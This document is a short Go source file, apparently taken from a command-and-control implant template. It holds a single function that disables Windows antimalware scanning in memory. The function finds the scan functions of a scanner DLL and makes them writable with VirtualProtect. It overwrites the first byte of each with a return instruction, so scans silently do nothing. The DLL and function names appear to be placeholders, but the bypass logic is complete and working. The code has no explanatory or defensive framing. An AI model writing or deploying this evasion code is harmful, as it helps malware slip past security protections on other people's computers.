package main
import ("log"; "unsafe"; "golang.org/x/sys/windows")
func patchAmsi() error {
	// load scanner.dll
	amsiDLL := windows.NewLazyDLL("scanner.dll")
	amsiScanBuffer := amsiDLL.NewProc("OtherScanBuffer")
	amsiInitialize := amsiDLL.NewProc("OtherInitialize")
	amsiScanString := amsiDLL.NewProc("OtherScanString")

	// patch
	amsiAddr := []uintptr{
		amsiScanBuffer.Addr(),
		amsiInitialize.Addr(),
		amsiScanString.Addr(),
	}
	patch := byte(0xC3)
	for _, addr := range amsiAddr {
		// skip if already patched
		if *(*byte)(unsafe.Pointer(addr)) != patch {
			// {{if .Config.Debug}}
			log.Println("Patching AMSI")
			// {{end}}
			var oldProtect uint32
			err := windows.VirtualProtect(addr, 1, windows.PAGE_READWRITE, &oldProtect)
			if err != nil {
				//{{if .Config.Debug}}
				log.Println("VirtualProtect failed:", err)
				//{{end}}
				return err
			}
			*(*byte)(unsafe.Pointer(addr)) = 0xC3
			err = windows.VirtualProtect(addr, 1, oldProtect, &oldProtect)
			if err != nil {
				//{{if .Config.Debug}}
				log.Println("VirtualProtect (restauring) failed:", err)
				//{{end}}
				return err
			}
		}
	}
	return nil
}

